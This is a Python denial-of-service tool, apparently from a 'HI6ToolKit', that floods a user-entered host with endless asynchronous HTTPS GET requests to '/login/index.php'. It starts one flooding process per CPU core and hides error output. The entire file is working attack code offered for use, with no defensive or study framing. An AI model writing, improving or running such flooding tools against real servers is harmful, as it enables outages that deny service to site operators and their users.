#!/usr/bin/python3
import socket, ssl
import sys, os
import asyncio
import signal
import multiprocessing as mp

class HTTP :
	def __init__(self, host : str, port : int, method : str, header : str, end : str, https : bool, quiet : bool, flood : bool) -> None :
		self.host = host
		self.port = int(port)
		self.method = method if (method in ("GET", "HEAD")) else "GET"
		self.header = header
		self.end = end if end else "/"
		self.https = bool(https)
		self.quiet = bool(quiet)
		self.flood = bool(flood)
		self.request_header = str()
		return

	def __repr__(self) -> str :
		items = "\n\t".join([f"{k} : {v}" for k, v in self.__dict__.items()])
		return f"{self.__class__}\n\t{items}"

	def __str__(self) -> str :
		return f"HTTP_Request : \n\t{self.host}\n\t{self.port}"

	async def prepare(self) -> str :
		if self.header : return self.header
		payload = [
			f"{self.method} {self.end} HTTP/1.1",
			f"Host: {self.host}",
			"User-Agent: HI6ToolKit",
			"Accept: */*",
			"Connection: keep-alive",
			"\r\n"
			]
		return "\r\n".join(payload)

	async def request(self) -> None :
		await asyncio.gather(asyncio.create_task(self.__request()), return_exceptions = True)
		return

	async def __request(self) -> None :
		reader, writer = await asyncio.open_connection(self.host, self.port, ssl = True if self.https else False)
		self.request_header = await self.prepare()
		writer.write(self.request_header.encode())
		await writer.drain()
		sock = writer.transport.get_extra_info("socket")
		sock.shutdown(SHUT_RDWR)
		writer.close()
		return

async def flood(host : str, port : int) -> None :
	loop = asyncio.get_running_loop()
	buffer = set()
	req = HTTP(host, port, None, None, "/login/index.php", True, False, True)
	while (True) :
		if (len(buffer) >= 128) :
			print("\x1b[31m[!] BUFFER is full, gathering...\x1b[0m")
			await asyncio.gather(*buffer, return_exceptions = True)
			print("\x1b[32m[+] gathered\x1b[0m")
		task = loop.create_task(req.request())
		buffer.add(task)
		task.add_done_callback(buffer.discard)
	return

def start(task_num : int, host : str, port : int) -> None :
	print(f"RUN task on cpu core {task_num}")
	asyncio.run(flood(host, port))
	return

def main() :
	host, port = (input("Host : "), int(input("Port : ")))
	proc = list()
	x = os.uname()
	print(f"\nuser {x.nodename} on {x.sysname}-{x.machine} using Cpython {os.sys.version}")
	print(f"\nstart \x1b[31mHTTP-GET\x1b[0m flood on https://{host}:{port}\n")
	print("use \x1b[93mctrl+c\x1b[0m to stop the program")
	print("initiating class \x1b[35mHTTP_Request()\x1b[0m...\n")
	for i in range(1, mp.cpu_count() + 1) :
		proc.append(mp.Process(target = start, args = (i, host, port)))
	for p in proc :
		p.start()
	return 0

if __name__ == "__main__" :
	sys.stderr = open(os.devnull, "w")
	try :
		main()
	except Exception as err:
		print(f"\x1b[!] ERROR -> {err}\x1b[0m")
